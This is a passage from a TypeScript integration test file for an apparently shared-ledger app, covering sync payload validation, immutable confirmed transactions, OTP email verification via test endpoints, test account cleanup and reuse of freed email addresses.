      // Verify mirrored transaction was actually created in counterparty ledger with inverted sign
      const [senderPull, counterpartyPull] = await Promise.all([
        request(server).post('/api/sync/restore').send({ userId: testUserA.id, mode: 'ONLINE' }),
        request(server).post('/api/sync/restore').send({ userId: testUserB.id, mode: 'ONLINE' }),
      ]);
      expect(senderPull.status).toBe(200);
      expect(counterpartyPull.status).toBe(200);
      const senderTx = (senderPull.body.transactions || []).find((t: any) => t.id === txId || t.originalTxId === txId);
      const mirrorTx = (counterpartyPull.body.transactions || []).find((t: any) => t.originalTxId === txId || t.id === `tx_mirror_${txId}` || t.id === txId);
      expect(senderTx).toBeDefined();
      expect(mirrorTx).toBeDefined();
      expect(mirrorTx.originalAmount).toBe(75);
      expect(mirrorTx.signedAmount).toBe(-75);
      expect(mirrorTx.status).toBe('PENDING_APPROVAL');
    });

    it('sanitizes sync/backup payload to accept zero/signed-negative and reject invalid NaN transactions', async () => {
      const invalidSyncRes = await request(server)
        .post('/api/sync/backup')
        .send({
          userId: testUserA.id,
          mode: 'ONLINE',
          transactions: [
            { id: `tx_bad_nan_${timestamp}`, originalAmount: 'bad_val', signedAmount: 'bad_val' },
          ],
        });
      expect(invalidSyncRes.status).toBe(400);

      const syncRes = await request(server)
        .post('/api/sync/backup')
        .send({
          userId: testUserA.id,
          mode: 'ONLINE',
          transactions: [
            { id: `tx_good_${timestamp}`, originalAmount: 50, signedAmount: 50, originalCurrency: 'USD', date: new Date().toISOString() },
            { id: `tx_zero_${timestamp}`, originalAmount: 0, signedAmount: 0, originalCurrency: 'USD', date: new Date().toISOString() },
            { id: `tx_neg_${timestamp}`, originalAmount: 25, signedAmount: -25, originalCurrency: 'USD', date: new Date().toISOString() },
          ],
        });

      expect(syncRes.status).toBe(200);
      expect(syncRes.body.success).toBe(true);

      // Verify stored transactions include the 3 valid numeric ones and excludes rejected NaN
      const pullRes = await request(server)
        .post('/api/sync/restore')
        .send({ userId: testUserA.id, mode: 'ONLINE' });

      expect(pullRes.status).toBe(200);
      const returnedTransactions = pullRes.body.transactions || pullRes.body.ledgers?.[`${testUserA.id}_${testUserA.id}_ONLINE`]?.transactions || [];
      const ids = returnedTransactions.map((t: any) => t.id);
      expect(ids).not.toContain(`tx_bad_nan_${timestamp}`);
      expect(ids).toContain(`tx_good_${timestamp}`);
      expect(ids).toContain(`tx_zero_${timestamp}`);
      expect(ids).toContain(`tx_neg_${timestamp}`);
      expect(
        ids.filter((id: string) =>
          id === `tx_good_${timestamp}` ||
          id === `tx_zero_${timestamp}` ||
          id === `tx_neg_${timestamp}` ||
          id === `tx_bad_nan_${timestamp}`
        ).length
      ).toBe(3);
    });

    it('prevents modifying or cancelling an already confirmed (immutable) transaction', async () => {
      const txId = `tx_imm_${timestamp}`;

      // 1. Create online transaction
      await request(server)
        .post('/api/transactions/create-online')
        .send({
          senderUserId: testUserA.id,
          senderUsername: testUserA.username,
          senderName: testUserA.name,
          targetUsername: testUserB.username,
          transaction: {
            id: txId,
            originalAmount: 120,
            signedAmount: 120,
            originalCurrency: 'USD',
            type: 'GIVE',
          },
        });

      // 2. Confirm the transaction
      const confirmRes = await request(server)
        .post('/api/transactions/respond-online')
        .send({
          responderUsername: testUserB.username,
          senderUsername: testUserA.username,
          actionType: 'CONFIRM',
          transactionId: txId,
          amount: 120,
          currency: 'USD',
        });
      expect(confirmRes.status).toBe(200);
      expect(confirmRes.body.finalStatus).toBe('CONFIRMED');

      // 3. Attempt to reject or cancel the confirmed transaction by the Debtor (testUserB)
      const debtorCancelAttempt = await request(server)
        .post('/api/transactions/respond-online')
        .send({
          responderUsername: testUserB.username,
          senderUsername: testUserA.username,
          actionType: 'REJECT',
          transactionId: txId,
          amount: 120,
          currency: 'USD',
          reason: 'Debtor malicious cancellation attempt',
        });

      expect([403, 409]).toContain(debtorCancelAttempt.status);
      expect(debtorCancelAttempt.body.success).toBe(false);
      expect(debtorCancelAttempt.body.error).toMatch(/موثقة|غير قابلة|تعديل|تم البت/i);

      // 4. Attempt to reject or cancel the confirmed transaction by the Creditor (testUserA)
      const creditorCancelAttempt = await request(server)
        .post('/api/transactions/respond-online')
        .send({
          responderUsername: testUserA.username,
          senderUsername: testUserB.username,
          actionType: 'REJECT',
          transactionId: txId,
          amount: 120,
          currency: 'USD',
          reason: 'Creditor unilateral modification attempt',
        });

      expect(creditorCancelAttempt.status).toBe(403);
      expect(creditorCancelAttempt.body.success).toBe(false);
      expect(creditorCancelAttempt.body.error).toMatch(/موثقة|غير قابلة|تعديل/i);
    });

    it('allows counterparty to legitimately reject a pending transaction with reason and updates finalStatus to REJECTED', async () => {
      const txRejectId = `tx_to_reject_${timestamp}`;
      // 1. Create a pending transaction
      const createRes = await request(server)
        .post('/api/transactions/create-online')
        .send({
          senderUserId: testUserA.id,
          senderUsername: testUserA.username,
          senderName: testUserA.name,
          targetUsername: testUserB.username,
          transaction: {
            id: txRejectId,
            originalAmount: 99,
            signedAmount: 99,
            originalCurrency: 'USD',
            type: 'GIVE',
            note: 'Pending transaction to reject',
          },
        });
      expect(createRes.status).toBe(200);

      // 2. Counterparty legitimately rejects the pending transaction
      const rejectRes = await request(server)
        .post('/api/transactions/respond-online')
        .send({
          responderUsername: testUserB.username,
          senderUsername: testUserA.username,
          actionType: 'REJECT',
          transactionId: txRejectId,
          amount: 99,
          currency: 'USD',
          reason: 'المبلغ غير دقيق وتم الاتفاق على رقم آخر',
        });

      expect(rejectRes.status).toBe(200);
      expect(rejectRes.body.finalStatus).toBe('REJECTED');
      expect(rejectRes.body.success).toBe(true);
    });
  });

  // =========================================================================
  // 8. 100% Real ONLINE Mode Lifecycle & Operations
  // =========================================================================
  describe('8. Real ONLINE Mode Lifecycle & Operations', () => {
    beforeEach(async () => {
      await ensureFriends(testUserA, testUserB);
    });
    it('verifies that accounts in ONLINE mode have emailVerified=true and valid online auth sessions', async () => {
      const loginResA = await request(server)
        .post('/api/auth/login')
        .send({
          identifier: testUserA.email,
          password: testUserA.password,
        });

      expect(loginResA.status).toBe(200);
      expect(loginResA.body.success).toBe(true);
      expect(loginResA.body.token).toBeDefined();
      expect(loginResA.body.user.emailVerified).toBe(true);

      const loginResB = await request(server)
        .post('/api/auth/login')
        .send({
          identifier: testUserB.username,
          password: testUserB.password,
        });

      expect(loginResB.status).toBe(200);
      expect(loginResB.body.success).toBe(true);
      expect(loginResB.body.token).toBeDefined();
      expect(loginResB.body.user.emailVerified).toBe(true);
    });

    it('finds verified online users in real-time online user search (/api/users/search)', async () => {
      const searchRes = await request(server)
        .get(`/api/users/search?q=${encodeURIComponent(testUserB.username)}`);

      expect(searchRes.status).toBe(200);
      expect(searchRes.body.success).toBe(true);
      expect(Array.isArray(searchRes.body.users)).toBe(true);
      const found = searchRes.body.users.find(
        (u: any) => u.username.toLowerCase() === testUserB.username.toLowerCase()
      );
      expect(found).toBeDefined();
      expect(found.username).toBe(testUserB.username);
    });

    it('creates a real online transaction with mode=ONLINE and status=PENDING_APPROVAL', async () => {
      await request(server).post('/api/test/seed-wallet-cash').send({
        userId: testUserA.id,
        mode: 'ONLINE',
        walletCash: 2000,
        currency: 'USD',
      });
      const onlineTxId = `tx_real_online_${timestamp}`;
      const createRes = await request(server)
        .post('/api/transactions/create-online')
        .send({
          senderUserId: testUserA.id,
          senderUsername: testUserA.username,
          senderName: testUserA.name,
          targetUsername: testUserB.username,
          transaction: {
            id: onlineTxId,
            originalAmount: 250,
            signedAmount: 250,
            originalCurrency: 'USD',
            type: 'GIVE',
            mode: 'ONLINE',
            status: 'PENDING_APPROVAL',
            description: 'Real Online Shared Dinner',
            date: new Date().toISOString(),
          },
        });

      expect(createRes.status).toBe(200);
      expect(createRes.body.success).toBe(true);
      expect(createRes.body.transaction).toBeDefined();
      expect(createRes.body.targetNotificationCreated).toBe(true);
    });

    it('counterparty responds and confirms the online transaction to CONFIRMED', async () => {
      const onlineTxId = `tx_real_online_${timestamp}`;
      const respondRes = await request(server)
        .post('/api/transactions/respond-online')
        .send({
          responderUsername: testUserB.username,
          senderUsername: testUserA.username,
          actionType: 'CONFIRM',
          transactionId: onlineTxId,
          amount: 250,
          currency: 'USD',
        });

      expect(respondRes.status).toBe(200);
      expect(respondRes.body.success).toBe(true);
      expect(respondRes.body.finalStatus).toBe('CONFIRMED');
    });

    it('synchronizes and persists full online ledger data (/api/sync/backup)', async () => {
      await request(server).post('/api/test/seed-wallet-cash').send({
        userId: testUserA.id,
        mode: 'ONLINE',
        walletCash: 500,
        currency: 'USD',
      });
      const syncRes = await request(server)
        .post('/api/sync/backup')
        .send({
          userId: testUserA.id,
          accountId: 'acc_current',
          mode: 'ONLINE',
          walletCash: 500,
          currency: 'USD',
          walletCurrency: 'USD',
          secondaryCurrency: 'LBP',
          contacts: [
            {
              id: `cnt_${testUserB.username}`,
              name: testUserB.name,
              serverUsername: testUserB.username,
              phone: '',
              isServerRegistered: true,
            },
          ],
          transactions: [
            {
              id: `tx_real_online_${timestamp}`,
              contactName: testUserB.name,
              contactServerUsername: testUserB.username,
              originalAmount: 250,
              signedAmount: 250,
              originalCurrency: 'USD',
              mode: 'ONLINE',
              status: 'CONFIRMED',
              date: new Date().toISOString(),
            },
          ],
        });

      expect(syncRes.status).toBe(200);
      expect(syncRes.body.success).toBe(true);

      // Verify pulling the online ledger back
      const pullRes = await request(server)
        .get(`/api/sync/pull?userId=${testUserA.id}&accountId=acc_current&mode=ONLINE`);

      expect(pullRes.status).toBe(200);
      expect(pullRes.body.success).toBe(true);
      expect(pullRes.body.walletCash).toBe(500);
      expect(pullRes.body.transactions.length).toBeGreaterThanOrEqual(1);
    });
  });

  // =========================================================================
  // 9. OTP Test Inspection, Server & Cloudflare Test Account Lifecycle & Full Cleanup
  // =========================================================================
  describe('9. OTP Test Inspection, Cloudflare & Server Test Account Lifecycle & Complete Cleanup', () => {
    const tempTestUser = {
      username: `fb_cleanup_${timestamp}`,
      email: `fb_cleanup_${timestamp}@example.com`,
      password: 'Password123!',
      name: 'Cloudflare Cleanup User',
    };
    let tempUserId = '';

    it('creates an online test account and verifies OTP retrieval via /api/test/get-otp without external mail client', async () => {
      // 1. Register test account
      const regRes = await request(server)
        .post('/api/auth/register-init')
        .send(tempTestUser);

      expect(regRes.status).toBe(201);
      expect(regRes.body.success).toBe(true);
      tempUserId = regRes.body.user.id;
      expect(tempUserId).toBeDefined();

      // 2. Dispatch verification OTP
      await request(server).post('/api/test/reset');
      const otpSendRes = await request(server)
        .post('/api/auth/send-verification-otp')
        .send({ email: tempTestUser.email, userId: tempUserId });

      expect(otpSendRes.body.success).toBe(true);

      // 3. Inspect active OTP via test inspection endpoint
      const getOtpRes = await request(server)
        .get(`/api/test/get-otp?email=${encodeURIComponent(tempTestUser.email)}`);

      expect(getOtpRes.status).toBe(200);
      expect(getOtpRes.body.success).toBe(true);
      expect(getOtpRes.body.otp).toMatch(/^\d{6}$/);

      // 4. Complete verification using the retrieved OTP
      const confirmRes = await request(server)
        .post('/api/auth/confirm-verify-email-otp')
        .send({
          email: tempTestUser.email,
          userId: tempUserId,
          otp: getOtpRes.body.otp,
        });

      expect(confirmRes.status).toBe(200);
      expect(confirmRes.body.success).toBe(true);
      expect(confirmRes.body.user?.emailVerified).toBe(true);
    });

    it('confirms the test account is active and marked taken across server availability checks', async () => {
      const checkRes = await request(server)
        .post('/api/auth/check-availability')
        .send({
          username: tempTestUser.username,
          email: tempTestUser.email,
        });

      expect(checkRes.status).toBe(200);
      expect(checkRes.body.usernameTaken).toBe(true);
      expect(checkRes.body.emailTaken).toBe(true);
    });

    it('permanently deletes the test account from server and Cloudflare (/api/test/delete-user)', async () => {
      const deleteRes = await request(server)
        .post('/api/test/delete-user')
        .send({
          userId: tempUserId,
          email: tempTestUser.email,
          username: tempTestUser.username,
        });

      expect(deleteRes.status).toBe(200);
      expect(deleteRes.body.success).toBe(true);
      expect(deleteRes.body.message).toMatch(/deleted/i);
    });

    it('confirms the test account is completely gone and its username/email are 100% available again', async () => {
      const postDeleteCheck = await request(server)
        .post('/api/auth/check-availability')
        .send({
          username: tempTestUser.username,
          email: tempTestUser.email,
        });

      expect(postDeleteCheck.status).toBe(200);
      expect(postDeleteCheck.body.usernameTaken).toBe(false);
      expect(postDeleteCheck.body.emailTaken).toBe(false);

      // Login attempt must fail with 401/404
      const loginAttempt = await request(server)
        .post('/api/auth/login')
        .send({
          identifier: tempTestUser.email,
          password: tempTestUser.password,
        });

      expect([401, 404]).toContain(loginAttempt.status);
      expect(loginAttempt.body.success).toBe(false);
    });
  });

  // =========================================================================
  // 10. دورة حياة التحقق من الحساب (قبل وبعد تغيير الإيميل، موثق وغير موثق، حساب جديد أو قائمة حسابات)
  // =========================================================================
  describe('10. Verification Lifecycle: Before/After Email Change, Verified/Unverified, New vs Accounts List', () => {
    const cycleTs = Date.now();
    const cycleUser = {
      username: `cycle_${cycleTs}`,
      email: `my.personal.gmail.${cycleTs}@gmail.com`,
      password: 'SafeCyclePass999!',
      name: 'Cycle Owner User',
      id: '',
    };
    const cycleSubAcct = {
      id: `acc_cycle_sub_${cycleTs}`,
      username: `cyclesub_${cycleTs}`,
      email: `cycle.sub.gmail.${cycleTs}@gmail.com`,
      name: 'Cycle Sub Account',
    };
    const newTargetEmail = `cycle_new_email_${cycleTs}@example.com`;

    it('creates new account in unverified state and recognizes own email as available without false conflict', async () => {
      const regRes = await request(server)
        .post('/api/auth/register-init')
        .send(cycleUser);

      expect([200, 201]).toContain(regRes.status);
      expect(regRes.body.success).toBe(true);
      cycleUser.id = regRes.body.user?.id;
      expect(cycleUser.id).toBeTruthy();
      expect(regRes.body.user?.emailVerified).toBe(false);

      // Check availability with owner credentials: MUST NOT claim email is taken!
      const availRes = await request(server)
        .post('/api/auth/check-availability')
        .send({
          email: cycleUser.email,
          userId: cycleUser.id,
          username: cycleUser.username,
          excludeUserId: cycleUser.id,
          excludeEmail: cycleUser.email,
          excludeUsername: cycleUser.username,
          currentEmail: cycleUser.email,
        });

      expect(availRes.status).toBe(200);
      expect(availRes.body.emailTaken).toBe(false);
    });

    it('verifies the new account BEFORE changing email via OTP flow', async () => {
      await request(server).post('/api/test/reset');

      const sendRes = await request(server)
        .post('/api/auth/send-verification-otp')
        .send({
          email: cycleUser.email,
          userId: cycleUser.id,
          username: cycleUser.username,
        });

      expect(sendRes.status).toBe(200);
      const otp = await fetchTestOtp(cycleUser.email, sendRes.body?.code);
      expect(otp).toBeTruthy();

      const confRes = await request(server)
        .post('/api/auth/confirm-verify-email-otp')
        .send({
          email: cycleUser.email,
          userId: cycleUser.id,
          otp,
        });

      expect(confRes.status).toBe(200);
      expect(confRes.body.success).toBe(true);
      expect(confRes.body.user?.emailVerified).toBe(true);
    });

    it('changes email of the verified account and verifies the account AFTER email change', async () => {
      await request(server).post('/api/test/reset');

      const sendChg = await request(server)
        .post('/api/auth/send-email-change-otp')
        .send({
          userId: cycleUser.id,
          currentEmail: cycleUser.email,
          newEmail: newTargetEmail,
          username: cycleUser.username,
          isUnverified: false,
        });

      expect(sendChg.status).toBe(200);
      let chgOtp = sendChg.body?.code;
      if (!chgOtp) {
        chgOtp = await fetchTestOtp(cycleUser.email);
        if (!chgOtp) chgOtp = await fetchTestOtp(newTargetEmail);
      }
      expect(chgOtp).toBeTruthy();

      const confChg = await request(server)
        .post('/api/auth/verify-email-change')
        .send({
          userId: cycleUser.id,
          otp: chgOtp,
          currentEmail: cycleUser.email,
          newEmail: newTargetEmail,
          username: cycleUser.username,
        });

      expect(confChg.status).toBe(200);
      expect(confChg.body.success).toBe(true);
      expect(confChg.body.user?.email).toBe(newTargetEmail);

      // Verify account after email change
      await request(server).post('/api/test/reset');
      const sendVerAfter = await request(server)
        .post('/api/auth/send-verification-otp')
        .send({
          email: newTargetEmail,
          userId: cycleUser.id,
          username: cycleUser.username,
        });

      expect(sendVerAfter.status).toBe(200);
      const afterOtp = await fetchTestOtp(newTargetEmail, sendVerAfter.body?.code);
      expect(afterOtp).toBeTruthy();

      const confAfter = await request(server)
        .post('/api/auth/confirm-verify-email-otp')
        .send({
          email: newTargetEmail,
          userId: cycleUser.id,
          otp: afterOtp,
        });

      expect(confAfter.status).toBe(200);
      expect(confAfter.body.success).toBe(true);
      expect(confAfter.body.user?.emailVerified).toBe(true);
    });

    it('allows restoring or changing back to user original Gmail without false collision ("وهو أصلاً لي")', async () => {
      await request(server).post('/api/test/reset');

      const restoreAvail = await request(server)
        .post('/api/auth/check-availability')
        .send({
          email: cycleUser.email,
          userId: cycleUser.id,
          username: cycleUser.username,
          excludeEmail: newTargetEmail,
          currentEmail: newTargetEmail,
        });

      expect(restoreAvail.status).toBe(200);
      expect(restoreAvail.body.emailTaken).toBe(false);
    });

    it('creates account in Accounts List (_accounts_list) and completes verification lifecycle', async () => {
      await request(server).post('/api/test/reset');

      // Sync sub-account into Accounts List via the real /api/sync/accounts endpoint
      const syncRes = await request(server)
        .post('/api/sync/accounts')
        .send({
          userId: cycleUser.id,
          accounts: [
            {
              id: cycleSubAcct.id,
              name: cycleSubAcct.name,
              username: cycleSubAcct.username,
              email: cycleSubAcct.email,
              emailVerified: false,
              mode: 'ONLINE',
            },
          ],
        });

      expect([200, 201]).toContain(syncRes.status);
      expect(syncRes.body.success).toBe(true);
      if (Array.isArray(syncRes.body?.accounts) && syncRes.body.accounts[0]?.id) {
        cycleSubAcct.id = syncRes.body.accounts[0].id;
      }

      const savedAccountsRes = await request(server)
        .post('/api/sync/get-accounts')
        .send({ userId: cycleUser.id });
      expect(savedAccountsRes.status).toBe(200);
      expect((savedAccountsRes.body.accounts || []).some((a: any) => a.id === cycleSubAcct.id)).toBe(true);

      // Availability check for Accounts List sub-account must NOT be taken for its owner
      const subAvail = await request(server)
        .post('/api/auth/check-availability')
        .send({
          email: cycleSubAcct.email,
          userId: cycleSubAcct.id,
          username: cycleSubAcct.username,
          excludeUserId: cycleSubAcct.id,
          excludeUsername: cycleSubAcct.username,
        });

      expect(subAvail.status).toBe(200);
      expect(subAvail.body.emailTaken).toBe(false);

      // Verify sub-account from Accounts List with OTP
      await request(server).post('/api/test/reset');
      const sendSubOtp = await request(server)
        .post('/api/auth/send-verification-otp')
        .send({
          email: cycleSubAcct.email,
          userId: cycleSubAcct.id,
          username: cycleSubAcct.username,
        });

      expect(sendSubOtp.status).toBe(200);
      const subOtp = await fetchTestOtp(cycleSubAcct.email, sendSubOtp.body?.code);
      expect(subOtp).toBeTruthy();

      const confSub = await request(server)
        .post('/api/auth/confirm-verify-email-otp')
        .send({
          email: cycleSubAcct.email,
          userId: cycleSubAcct.id,
          otp: subOtp,
        });

      expect(confSub.status).toBe(200);
      expect(confSub.body.success).toBe(true);
      expect(confSub.body.user?.emailVerified).toBe(true);
    });

    // =========================================================================
    // 10.B. Symmetrical Freed Email Re-use Across All Origins Matrix
    // Permutation 1: New Reg ➔ Accounts List Sub-Account
    // Permutation 2: Accounts List Sub-Account ➔ New Reg
    // Permutation 3: Accounts List Sub-Account ➔ Another Accounts List Sub-Account
    // Permutation 4: New Reg ➔ Another New Reg
    // =========================================================================
    describe('10.B. Symmetrical Freed Email Re-use Across All Origins Matrix', () => {
      const matrixTs = Date.now();

      it('Permutation 1: New Reg changes email ➔ freed old email is accepted in Accounts List Sub-Account without rejection', async () => {
        await request(server).post('/api/test/reset');

        const p1OldEmail = `p1_old_${matrixTs}@fairshare-test.org`;
        const p1NewEmail = `p1_new_${matrixTs}@fairshare-test.org`;
        const p1User = {
          username: `p1_reg_${matrixTs.toString().slice(-6)}`,
          email: p1OldEmail,
          password: 'PassP1#2026!Str0ng',
          name: 'P1 Reg User',
        };

        // 1. Register main user with p1OldEmail
        const regRes = await request(server).post('/api/auth/register-init').send(p1User);
        expect([200, 201]).toContain(regRes.status);
        const p1UserId = regRes.body.user.id;

        // 2. Change email of P1 user to p1NewEmail
        const sendOtpRes = await request(server).post('/api/auth/send-email-change-otp').send({
          userId: p1UserId,
          currentEmail: p1OldEmail,
          newEmail: p1NewEmail,
          username: p1User.username,
          isUnverified: true,
        });
        expect(sendOtpRes.status).toBe(200);
        const otpCode = sendOtpRes.body?.code || (await fetchTestOtp(p1NewEmail)) || (await fetchTestOtp(p1OldEmail));
        expect(otpCode).toBeTruthy();

        const verifyRes = await request(server).post('/api/auth/verify-email-change').send({
          userId: p1UserId,
          otp: otpCode,
          currentEmail: p1OldEmail,
          newEmail: p1NewEmail,
          username: p1User.username,
        });
        expect(verifyRes.status).toBe(200);
        expect(verifyRes.body.success).toBe(true);

        // 3. Confirm p1OldEmail is freed in check-availability
        const availCheck = await request(server).post('/api/auth/check-availability').send({
          email: p1OldEmail,
        });
        expect(availCheck.status).toBe(200);
        expect(availCheck.body.emailTaken).toBe(false);

        // 4. Create an account in the Accounts List using the exact freed p1OldEmail
        const subAccP1 = {
          id: `acc_sub_p1_${matrixTs}`,
          name: 'Sub From Freed Email',
          username: `sub_p1_${matrixTs.toString().slice(-6)}`,
          email: p1OldEmail,
          password: 'SubPass#2026!P1',
          mode: 'ONLINE' as const,
        };

        const syncRes = await request(server).post('/api/sync/accounts').send({
          userId: `owner_p1_${matrixTs}`,
          accounts: [subAccP1],
        });
        expect(syncRes.status).toBe(200);

        // 5. Verify the sub-account can complete verification and login with p1OldEmail without conflict
        await request(server).post('/api/test/reset');
        const sendSubOtp = await request(server).post('/api/auth/send-verification-otp').send({
          email: p1OldEmail,
          userId: subAccP1.id,
          username: subAccP1.username,
        });
        expect(sendSubOtp.status).toBe(200);
        const subOtpCode = sendSubOtp.body?.code || (await fetchTestOtp(p1OldEmail));
        expect(subOtpCode).toBeTruthy();

        const confSubOtp = await request(server).post('/api/auth/confirm-verify-email-otp').send({
          email: p1OldEmail,
          userId: subAccP1.id,
          otp: subOtpCode,
        });
        expect(confSubOtp.status).toBe(200);
        expect(confSubOtp.body.success).toBe(true);

        const loginSub = await request(server).post('/api/auth/login').send({
          identifier: p1OldEmail,
          password: subAccP1.password,
        });
        expect(loginSub.status).toBe(200);
        expect(loginSub.body.user.email).toBe(p1OldEmail);
      });

      it('Permutation 2: Accounts List Sub-Account changes email ➔ freed old email is accepted in New Reg without rejection', async () => {
        await request(server).post('/api/test/reset');

        const p2OldEmail = `p2_old_${matrixTs}@fairshare-test.org`;
        const p2NewEmail = `p2_new_${matrixTs}@fairshare-test.org`;
        const subAccP2 = {
          id: `acc_sub_p2_${matrixTs}`,
          name: 'Sub P2 Original',
          username: `sub_p2_${matrixTs.toString().slice(-6)}`,
          email: p2OldEmail,
          password: 'SubPass#2026!P2',
          mode: 'ONLINE' as const,
        };

        // 1. Create sub-account in Accounts List
        const syncSub = await request(server).post('/api/sync/accounts').send({
          userId: `owner_p2_${matrixTs}`,
          accounts: [subAccP2],
        });
        expect(syncSub.status).toBe(200);

        // 2. Change sub-account email to p2NewEmail
        const sendOtpRes = await request(server).post('/api/auth/send-email-change-otp').send({
          userId: subAccP2.id,
          currentEmail: p2OldEmail,
          newEmail: p2NewEmail,
          username: subAccP2.username,
          isUnverified: true,
        });
        expect(sendOtpRes.status).toBe(200);
        const otpCode = sendOtpRes.body?.code || (await fetchTestOtp(p2NewEmail)) || (await fetchTestOtp(p2OldEmail));
        expect(otpCode).toBeTruthy();

        const verifyRes = await request(server).post('/api/auth/verify-email-change').send({
          userId: subAccP2.id,
          otp: otpCode,
          currentEmail: p2OldEmail,
          newEmail: p2NewEmail,
          username: subAccP2.username,
        });
        expect(verifyRes.status).toBe(200);
        expect(verifyRes.body.success).toBe(true);

        // 3. Confirm p2OldEmail is freed in check-availability
        const availCheck = await request(server).post('/api/auth/check-availability').send({
          email: p2OldEmail,
        });
        expect(availCheck.status).toBe(200);
        expect(availCheck.body.emailTaken).toBe(false);

        // 4. Register a brand new main user from New Registration using p2OldEmail
        const newRegUserP2 = {
          username: `reg_p2_${matrixTs.toString().slice(-6)}`,
          email: p2OldEmail,
          password: 'RegPass#2026!P2',
          name: 'New Reg Using Freed Sub Email',
        };
        const regRes = await request(server).post('/api/auth/register-init').send(newRegUserP2);
        expect([200, 201]).toContain(regRes.status);
        expect(regRes.body.success).toBe(true);
        expect(regRes.body.user.email).toBe(p2OldEmail);

        // 5. Verify the new user can log in with p2OldEmail
        const loginNewReg = await request(server).post('/api/auth/login').send({
          identifier: p2OldEmail,
          password: newRegUserP2.password,
        });
        expect(loginNewReg.status).toBe(200);
        expect(loginNewReg.body.user.email).toBe(p2OldEmail);
      });

      it('Permutation 3: Accounts List Sub-Account changes email ➔ freed old email is accepted in another Accounts List Sub-Account', async () => {
        await request(server).post('/api/test/reset');

        const p3OldEmail = `p3_old_${matrixTs}@fairshare-test.org`;
        const p3NewEmail = `p3_new_${matrixTs}@fairshare-test.org`;
        const subAccP3A = {
          id: `acc_sub_p3a_${matrixTs}`,
          name: 'Sub P3A First',
          username: `sub_p3a_${matrixTs.toString().slice(-6)}`,
          email: p3OldEmail,
          password: 'SubPass#2026!P3A',
          mode: 'ONLINE' as const,
        };

        // 1. Create sub-account P3A
        await request(server).post('/api/sync/accounts').send({
          userId: `owner_p3_${matrixTs}`,
          accounts: [subAccP3A],
        });

        // 2. Change sub-account P3A email to p3NewEmail
        const sendOtpRes = await request(server).post('/api/auth/send-email-change-otp').send({
          userId: subAccP3A.id,
          currentEmail: p3OldEmail,
          newEmail: p3NewEmail,
          username: subAccP3A.username,
          isUnverified: true,
        });
        expect(sendOtpRes.status).toBe(200);
        const otpCode = sendOtpRes.body?.code || (await fetchTestOtp(p3NewEmail)) || (await fetchTestOtp(p3OldEmail));
        expect(otpCode).toBeTruthy();

        const verifyRes = await request(server).post('/api/auth/verify-email-change').send({
          userId: subAccP3A.id,
          otp: otpCode,
          currentEmail: p3OldEmail,
          newEmail: p3NewEmail,
          username: subAccP3A.username,
        });
        expect(verifyRes.status).toBe(200);
        expect(verifyRes.body.success).toBe(true);

        // 3. Confirm p3OldEmail is freed
        const availCheck = await request(server).post('/api/auth/check-availability').send({
          email: p3OldEmail,
        });
        expect(availCheck.status).toBe(200);
        expect(availCheck.body.emailTaken).toBe(false);

        // 4. Create another sub-account P3B (different owner or same) using p3OldEmail
        const subAccP3B = {
          id: `acc_sub_p3b_${matrixTs}`,
          name: 'Sub P3B Second',
          username: `sub_p3b_${matrixTs.toString().slice(-6)}`,
          email: p3OldEmail,
          password: 'SubPass#2026!P3B',
          mode: 'ONLINE' as const,
        };

        const syncResB = await request(server).post('/api/sync/accounts').send({
          userId: `owner_p3b_${matrixTs}`,
          accounts: [subAccP3B],
        });
        expect(syncResB.status).toBe(200);

        // 5. Verify Sub P3B can verify OTP and log in with p3OldEmail
        await request(server).post('/api/test/reset');
        const sendSubOtp = await request(server).post('/api/auth/send-verification-otp').send({
          email: p3OldEmail,
          userId: subAccP3B.id,
          username: subAccP3B.username,
        });
        expect(sendSubOtp.status).toBe(200);
        const subOtpCode = sendSubOtp.body?.code || (await fetchTestOtp(p3OldEmail));
        expect(subOtpCode).toBeTruthy();

        const confSubOtp = await request(server).post('/api/auth/confirm-verify-email-otp').send({
          email: p3OldEmail,
          userId: subAccP3B.id,
          otp: subOtpCode,
        });
        expect(confSubOtp.status).toBe(200);
        expect(confSubOtp.body.success).toBe(true);

        const loginSubB = await request(server).post('/api/auth/login').send({
          identifier: p3OldEmail,
          password: subAccP3B.password,
        });
        expect(loginSubB.status).toBe(200);
        expect(loginSubB.body.user.email).toBe(p3OldEmail);
      });

      it('Permutation 4: New Reg changes email ➔ freed old email is accepted in another New Reg account', async () => {
        await request(server).post('/api/test/reset');

        const p4OldEmail = `p4_old_${matrixTs}@fairshare-test.org`;
        const p4NewEmail = `p4_new_${matrixTs}@fairshare-test.org`;
        const userP4A = {
          username: `p4a_reg_${matrixTs.toString().slice(-6)}`,
          email: p4OldEmail,
          password: 'PassP4A#2026!Str0ng',
          name: 'P4A Reg User',
        };

        // 1. Register User P4A
        const regA = await request(server).post('/api/auth/register-init').send(userP4A);
        expect([200, 201]).toContain(regA.status);
        const p4AUserId = regA.body.user.id;

        // 2. Change email of User P4A to p4NewEmail
        const sendOtpRes = await request(server).post('/api/auth/send-email-change-otp').send({
          userId: p4AUserId,
          currentEmail: p4OldEmail,
          newEmail: p4NewEmail,
          username: userP4A.username,
          isUnverified: true,
        });
        expect(sendOtpRes.status).toBe(200);
        const otpCode = sendOtpRes.body?.code || (await fetchTestOtp(p4NewEmail)) || (await fetchTestOtp(p4OldEmail));
        expect(otpCode).toBeTruthy();

        const verifyRes = await request(server).post('/api/auth/verify-email-change').send({
          userId: p4AUserId,
          otp: otpCode,
          currentEmail: p4OldEmail,
          newEmail: p4NewEmail,
          username: userP4A.username,
        });
        expect(verifyRes.status).toBe(200);
        expect(verifyRes.body.success).toBe(true);

        // 3. Confirm p4OldEmail is freed
        const availCheck = await request(server).post('/api/auth/check-availability').send({
          email: p4OldEmail,
        });
        expect(availCheck.status).toBe(200);
        expect(availCheck.body.emailTaken).toBe(false);

        // 4. Register another User P4B from New Registration with p4OldEmail
        const userP4B = {
          username: `p4b_reg_${matrixTs.toString().slice(-6)}`,
          email: p4OldEmail,
          password: 'PassP4B#2026!Str0ng',
          name: 'P4B Reg User Using Freed Email',
        };
        const regB = await request(server).post('/api/auth/register-init').send(userP4B);
        expect([200, 201]).toContain(regB.status);
        expect(regB.body.success).toBe(true);
        expect(regB.body.user.email).toBe(p4OldEmail);

        // 5. Verify User P4B can log in with p4OldEmail
        const loginP4B = await request(server).post('/api/auth/login').send({
          identifier: p4OldEmail,
          password: userP4B.password,
        });
        expect(loginP4B.status).toBe(200);
        expect(loginP4B.body.user.email).toBe(p4OldEmail);
      });
    });
  });

  // =========================================================================
  // 11. Advanced Security & Attack Prevention (Replay, Brute-Force, Token Revocation, Case Sensitivity)
